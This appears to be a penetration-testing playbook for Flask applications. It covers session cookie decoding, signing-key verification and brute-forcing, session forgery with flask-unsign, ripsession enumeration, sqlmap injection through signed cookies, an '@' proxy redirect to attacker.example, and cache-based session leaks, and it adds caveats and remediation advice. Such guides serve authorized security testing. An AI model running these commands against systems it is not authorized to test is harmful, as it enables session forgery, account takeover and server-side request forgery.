## Flask Session Cookie Triage

**When to use:** Target is a Flask app (headers, `Set-Cookie: session=`, `/static/`, Jinja tracebacks, or a `flask` framework fingerprint) and you want to know what the client-side session holds before touching authentication.

1. Capture the raw cookie. Note the cookie name (`session` by default), whether it has one or three dot-separated segments, and whether the first segment starts with `.` (compressed payload).
2. Treat the cookie as signed, not encrypted: contents are readable, tampering requires the app's `SECRET_KEY`.
3. Never submit real production cookies to third-party decoders or online brute-force services.
4. Decode locally (see next techniques) and inspect the JSON for role flags, user IDs, CSRF tokens, and any nested blob under a ` b` key (tagged bytes → potential pickle).
5. Do not treat decoding as key recovery; it proves nothing about the signature.

## Manual Base64 Session Decoding

**When to use:** You need to read a session payload quickly and the cookie is uncompressed.

1. Take the segment before the first `.`.
2. Add `=` padding to a multiple of 4.
3. Decode URL-safe Base64.
4. If the payload segment begins with `.`, it is zlib-compressed — strip the leading dot, then:

```
echo "ImhlbGxvIg" | base64 -d
```

5. Precondition: uncompressed cookies only. A compressed cookie fails with garbage bytes.
6. Limitation: decoding neither verifies the signature nor reveals the secret key.

## Tagged Bytes and Pickle Inspection in Sessions

**When to use:** The decoded session JSON contains a key starting with `_` + `b` (tagged bytes) whose value is Base64 — typically a serialized OAuth flow object.

1. Locate the tagged-bytes key in the parsed session JSON.
2. Base64-decode its value.
3. Inspect with `pickletools.dis()` only. **Do not** call `pickle.loads()` locally — the blob is attacker-controlled input from the server.
4. Precondition: the affected app stores a pickled OAuth flow in the session (one known implementation used `google_oauth2_flow_*` keys and reused the OAuth client secret as the Flask signing key — an application bug, not Flask behavior).

```
import base64, pickletools
flow_key = next(k for k in session if k.startswith("google_oauth2_flow_"))
blob = base64.b64decode(session[flow_key][" b"])
pickletools.dis(blob)
```

5. Outcome: a leaked client secret inside the flow object. If it is also the Flask signing key, escalate to key-recovery verification, then to forged-session pickle deserialization.
6. Same flaw may exist on sibling deployments sharing the signing key.

## Flask Signing Key Recovery and Verification

**When to use:** You have a candidate `SECRET_KEY` (leaked in a blob, config, JS bundle, or a common-password list) and need proof it signs the target's session cookie.

1. Split the cookie value from the right into `payload`, `timestamp`, `signature`.
2. Derive the HMAC key the way the target's `itsdangerous` does for this cookie format: `HMAC-SHA1(candidate_secret, "cookie-session")`.
3. Compute `HMAC-SHA1(derived, "payload.timestamp")` and compare to the Base64url-decoded signature with a constant-time compare.
4. A match proves the candidate key can sign modified session data for this deployment.

```
import base64, hmac
payload, timestamp, signature = cookie.rsplit(".", 2)
derived = hmac.digest(candidate_secret, b"cookie-session", "sha1")
expected = hmac.digest(derived, f"{payload}.{timestamp}".encode(), "sha1")
actual = base64.urlsafe_b64decode(signature + "=" * (-len(signature) % 4))
print(hmac.compare_digest(expected, actual))
```

5. Precondition: this derivation matches the target's cookie-session scheme (HMAC-SHA1 `itsdangerous` signer). Other signing configurations (different digest, salt, or serializer) require adjusting step 2–3.
6. Once confirmed, forge session fields (see Flask-Unsign) and check whether any callback unpickles a flow stored in those fields → deserialization path.

## Flask-Unsign

**When to use:** You need to decode sessions, brute-force the secret key, or sign an arbitrary session payload for a Flask target.

1. Install.

```
pip3 install flask-unsign
```

2. Decode a cookie for inspection.

```
flask-unsign --decode --cookie 'eyJsb2dnZWRfaW4iOmZhbHNlfQ.XDuWxQ.E2Pyb6x3w-NODuflHoGnZOEpbH8'
```

3. Brute-force the secret. Use `--no-literal-eval` so no candidate is evaluated as Python.

```
flask-unsign --wordlist /usr/share/wordlists/rockyou.txt --unsign --cookie ' ' --no-literal-eval
```

4. Sign a modified session with a known key.

```
flask-unsign --sign --cookie "{'logged_in': True}" --secret 'CHANGEME'
```

5. Legacy (old Flask / old itsdangerous versions):

```
flask-unsign --sign --cookie "{'logged_in': True}" --secret 'CHANGEME' --legacy
```

6. Preconditions: authorized test only; a wordlist is required for step 3; the `--legacy` flag is required only for pre-0.24-style signing.
7. Output cookie value must then be sent as `Cookie: session=<value>`.

## RIPsession

**When to use:** You have a known Flask secret and want to drive authenticated requests with a forged session, then detect the app's "not logged in" response for mass account/ID testing.

1. Point at the target URL.
2. Supply the forged session cookie dict, the secret, the response string that indicates failure, and a wordlist of candidate values (usernames, IDs, emails).
3. Precondition: `flask-unsign` must be installed and functional; the secret must be valid for the target.

```
ripsession -u 10.10.11.100 -c "{'logged_in': True, 'username': 'changeMe'}" -s password123 -f "user doesn't exist" -w wordlist.txt
```

## SQL Injection via a Flask Session Cookie with sqlmap

**When to use:** The application evaluates a session field in a SQL query (e.g., username lookup) and you have the signing secret.

1. Build the `sqlmap` command with `--eval` so the payload is signed with the known Flask secret before each request.
2. Use `--cookie` to inject the session, `--prefix`/`--suffix` if the value sits inside a larger string, and `--technique`/`--level` per the injection point.
3. Precondition: valid Flask secret; the injectable field must be reachable inside the session cookie, not only in a GET parameter.
4. Verify with `--batch` and a marked payload before reporting.

## Proxy URL Concatenation via an `@` Request Target

**When to use:** The app proxies requests to a fixed upstream by string-concatenating a user-controlled path onto a URL authority, and you need to redirect the fetch to a host you control.

1. Confirm the app builds the destination by concatenation rather than a parsed URL join. Vulnerable pattern:

```
from flask import Flask
from requests import get

app = Flask('__main__')
SITE_NAME = 'https://google.com'

@app.route('/', defaults={'path': ''})
@app.route('/ ')
def proxy(path):
return get(f'{SITE_NAME}{path}').content

app.run(host='0.0.0.0', port=8080)
```

2. Send a request target beginning with `@`, so the text after `@` becomes the new host in the constructed URL (`https://google.com@attacker.example`):

```
GET @/ HTTP/1.1
Host: target.com
Connection: close
```

3. Variant path value: `@attacker.example` (with the trailing path as needed).
4. Preconditions: HTTP parser inconsistency must route the `@`-prefixed target to the Flask route; the app must concatenate rather than validate; the upstream client must honor userinfo-in-URL semantics.
5. This is an application-level URL-construction flaw, not inherent Flask SSRF. Report it as such with the parsed-destination evidence.
6. Remediation guidance: parse the destination, enforce a scheme+host allowlist, and reject ambiguous request targets.

## Cache-Borne Session Data Leakage

**When to use:** A caching proxy sits in front of the app and responses vary by session cookie.

1. Request the same URL as two controlled accounts (A and B) and once with no cookie.
2. Compare bodies and `Set-Cookie` headers; look for a cache hit (Age, `X-Cache`, `Cache-Control` positive) and cross-identity reuse of body data or another user's `Set-Cookie`.
3. Absent `Vary: Cookie` alone is **not** a leak — confirm actual cross-identity reuse before reporting.
4. Preconditions: a shared cache that stores cookie-bearing responses, no `private`/`no-store` directive, and a reachable differing-by-identity response.
5. Related workflows: cache poisoning and cache deception.

## `Vary: Cookie` Suppression by Flask Session Access Pattern

**When to use:** Cache behavior is inconclusive, or you are doing white-box review of Flask code and suspect the app omits `Vary: Cookie` on session-dependent responses.

| Branch | Precondition | Result |
| --- | --- | --- |
| Permanent session refresh | `session.permanent = True`, default `SESSION_REFRESH_EACH_REQUEST`, response not accessed during the request | `Vary: Cookie` omitted; a proxy caching cookie responses may serve one identity's body to another |
| Key-only session access | Session read by key only (e.g. `"user_id" in session`), value neither read nor modified | `Vary: Cookie` may be omitted |

1. In white-box review, locate session writes/touches and key-only reads in the request path.
2. Confirm the response actually varies by identity before treating the branch as exploitable.
3. Required stack for the leak: caching proxy that stores cookie-bearing responses + no private cache directive.
4. Verify by replaying the same URL across two accounts against the cached path.
